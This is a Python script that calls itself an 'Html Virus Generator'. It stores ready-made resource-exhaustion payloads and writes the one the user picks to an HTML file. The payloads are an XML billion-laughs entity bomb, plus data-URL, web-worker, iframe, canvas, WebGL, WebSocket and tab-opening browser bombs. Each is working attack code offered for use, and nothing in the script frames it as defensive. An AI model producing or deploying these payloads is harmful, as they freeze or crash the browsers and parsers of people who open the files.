

exploits = [

["XML (Billion Laughs)",
'''
<?xml version="1.0"?>
<!DOCTYPE bomb [
  <!ENTITY a "A">
  <!ENTITY b1 "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
  <!ENTITY b2 "&b1;&b1;&b1;&b1;&b1;&b1;&b1;&b1;&b1;&b1;">
  <!ENTITY b3 "&b2;&b2;&b2;&b2;&b2;&b2;&b2;&b2;&b2;&b2;">
  <!ENTITY b4 "&b3;&b3;&b3;&b3;&b3;&b3;&b3;&b3;&b3;&b3;">
  <!ENTITY b5 "&b4;&b4;&b4;&b4;&b4;&b4;&b4;&b4;&b4;&b4;">
  <!ENTITY b6 "&b5;&b5;&b5;&b5;&b5;&b5;&b5;&b5;&b5;&b5;">
  <!ENTITY b7 "&b6;&b6;&b6;&b6;&b6;&b6;&b6;&b6;&b6;&b6;">
  <!ENTITY b8 "&b7;&b7;&b7;&b7;&b7;&b7;&b7;&b7;&b7;&b7;">
  <!ENTITY b9 "&b8;&b8;&b8;&b8;&b8;&b8;&b8;&b8;&b8;&b8;">
  <!ENTITY b10 "&b9;&b9;&b9;&b9;&b9;&b9;&b9;&b9;&b9;&b9;">
  <!ENTITY b11 "&b10;&b10;&b10;&b10;&b10;&b10;&b10;&b10;&b10;&b10;">
  <!ENTITY b12 "&b11;&b11;&b11;&b11;&b11;&b11;&b11;&b11;&b11;&b11;">
]>
<root>
  &b12;&b12;&b12;&b12;
  <xi:include href="bomb.xml" xmlns:xi="http://www.w3.org/2001/XInclude"/>
  <xi:include href="bomb2.xml" xmlns:xi="http://www.w3.org/2001/XInclude"/>
</root>
'''
],


["Data Url Bomb",
'''
<!DOCTYPE html>
<html>
<body>
  <script>
    const large = 'data:image/png;base64,' + 'A'.repeat(50e6);
    while (true) {
      const img = new Image();
      img.src = large;
      document.body.appendChild(img);
    }
  </script>
</body>
</html>
'''
],



["CPU Worker Bomb",
'''
<!DOCTYPE html>
<html>
<body>
  <script>
    while(true) {
      const blob = new Blob([`
        while(true){console.error('€¢'.repeat(2e4));}
      `], { type: 'application/javascript' });
      new Worker(URL.createObjectURL(blob));
    }
    while(true){}
  </script>
</body>
</html>
'''

],


["Iframe bomb"
,'''

```html
<!-- index.html -->
<iframe src="frame.html"></iframe>
```

```html
<!-- frame.html -->
<script>
  for (let i=0;i<1000;i++){
    parent.postMessage('X'.repeat(1e6), '*');
  }
  document.write('<iframe src="frame.html"></iframe>');
</script>
```
'''
],

["Canvas Bomb",
'''
<canvas id="c"></canvas>
<script>
  const c = document.getElementById('c');
  c.width = c.height = 10000;
  const ctx = c.getContext('2d');
  const img = new Image();
  img.src = 'huge.jpg';
  img.onload = () => {
    for(let i=0;i<50;i++){
      ctx.drawImage(img, 0, 0);
    }
    c.toBlob(() => {});
  };
</script>
'''
],

["Canvas/WebGL Bomb",
'''
<canvas id="gl"></canvas>
<script>
  const gl = document.getElementById('gl').getContext('webgl');
  function draw() {
    gl.clear(gl.COLOR_BUFFER_BIT);
    gl.drawArrays(gl.POINTS, 0, 1e7);
    requestAnimationFrame(draw);
  }
  draw();
</script>
'''
],

["Web Socket Bomb",
'''
<script>
  while(true){
    const ws = new WebSocket('wss://example.com/slow');
    ws.onopen = ()=> ws.send('X'.repeat(1e6));
  }
</script>
'''
],

["Super Tab Bomb",
'''
<!DOCTYPE html>
<html lang="fa">
<head>
  <meta charset="UTF-8">
  <title>Self‑Opening Loop</title>
</head>
<body>
  <script>
    while (true) {
      window.open(location.href, '_blank');
    }
  </script>
<
/body>
</html>
'''
]]


from rich import print
import os


print("""
[bold green]


 _   _ _             _  __     ___                  
| | | | |_ _ __ ___ | | \ \   / (_)_ __ _   _ ___   
| |_| | __| '_ ` _ \| |  \ \ / /| | '__| | | / __|  
|  _  | |_| | | | | | |   \ V / | | |  | |_| \__ \  
|_| |_|\__|_| |_| |_|_|    \_/  |_|_|_  \__,_|___/  
     / ___| ___ _ __   ___ _ __ __ _| |_ ___  _ __  
    | |  _ / _ \ '_ \ / _ \ '__/ _` | __/ _ \| '__| 
    | |_| |  __/ | | |  __/ | | (_| | || (_) | |    
     \____|\___|_| |_|\___|_|  \__,_|\__\___/|_|    


""")


i=0
for exploit in exploits:
    print(f"    [bold green][ {i} ][/] [bold yellow]{exploit[0]}[/]")
    i+=1


while True:
    try:
        print("\n\n  [bold red] Enter Number >> [/]",end='')
        num=(int(input()))
        break
    except:
        print("Enter a number!")

print(f"[bold green] {exploits[num][0]} Generating...")

file=open(f'{exploits[num][0].replace(" ","_")}.html',"w+")
file.write(exploits[num][1])
file.close()

print(f"""[bold yellow]    Virus Saved in {os.getcwd()}   with name {exploits[num][0].replace(" ","_")}.html""")
